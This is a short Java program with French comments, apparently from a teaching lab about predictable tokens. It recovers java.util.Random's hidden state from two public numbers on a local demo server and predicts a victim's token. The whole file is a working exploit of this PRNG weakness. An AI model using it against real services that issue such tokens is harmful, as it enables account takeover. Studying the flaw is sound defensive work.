// L'ATTAQUANT. Tu lui donnes les 2 numéros publics lus dans le navigateur,
// il retrouve l'état caché et prédit le jeton de la victime.
//
// Lancer :  java Attacker <numero1> <numero2>
// (compile d'abord avec : javac VulnServer.java Attacker.java  — ou tout le dossier)
public class Attacker {

    static final long MULT = 0x5DEECE66DL, ADD = 0xBL, MASK = (1L << 48) - 1;

    static long step(long s) { return (s * MULT + ADD) & MASK; }

    public static void main(String[] args) {
        if (args.length != 2) {
            System.out.println("Usage : java Attacker <numero1> <numero2>");
            System.out.println("(les 2 numeros lus sur http://localhost:8000/order)");
            return;
        }
        int first = Integer.parseInt(args[0].trim());
        int second = Integer.parseInt(args[1].trim());

        // Le 1er numero donne 32 bits de l'etat (48 bits). On teste les 2^16 restants.
        long high = (first & 0xFFFFFFFFL) << 16;
        long state = -1;
        for (long low = 0; low < (1L << 16); low++) {
            long candidate = step(high | low);
            if ((int) (candidate >>> 16) == second) { state = candidate; break; }
        }
        if (state < 0) {
            System.out.println("Aucun etat trouve : ces numeros ne viennent pas de java.util.Random.");
            return;
        }

        // On continue la meme suite : les 2 tirages suivants forment le jeton.
        state = step(state);
        int t1 = (int) (state >>> 16);
        state = step(state);
        int t2 = (int) (state >>> 16);

        System.out.printf("Jeton predit : %08x%08x%n", t1, t2);
        System.out.println("Ouvre maintenant http://localhost:8000/victim-token : c'est le meme.");
    }
}
